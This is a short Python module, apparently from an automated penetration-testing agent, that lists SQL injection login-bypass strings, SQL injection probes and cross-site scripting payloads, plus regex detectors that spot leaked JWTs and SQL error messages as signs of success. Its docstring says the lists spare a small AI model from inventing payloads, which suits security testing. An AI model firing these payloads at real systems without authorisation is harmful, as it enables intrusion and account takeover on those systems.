"""Curated payload libraries + success detectors. The playbook tries these
deterministically so the model never has to invent a payload (the reliability
fix for a small model). Verification is still done independently by the validator."""
import re

AUTH = ["' OR 1=1--", "' OR '1'='1'--", "' OR 1=1#", "admin'--", "') OR ('1'='1'--"]
SQLI = ["'", "1'", "1' OR '1'='1'--", "1' AND '1'='2", "1' UNION SELECT NULL--", "1');--"]
XSS  = ["<script>alert(1)</script>", "<iframe src=javascript:alert(1)>",
        "\"><script>alert(1)</script>", "<img src=x onerror=alert(1)>"]

_JWT = re.compile(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+")
_SQLERR = re.compile(r"(SQLITE_ERROR|incomplete input|unrecognized token|SQL syntax|"
                     r"SQLSTATE|sqlite3\.\w+Error|near \"[^\"]*\": syntax error)", re.I)

def has_jwt(s): return bool(_JWT.search(s or ""))
def has_sqlerror(s): return bool(_SQLERR.search(s or ""))
def reflected(payload, s): return payload in (s or "")
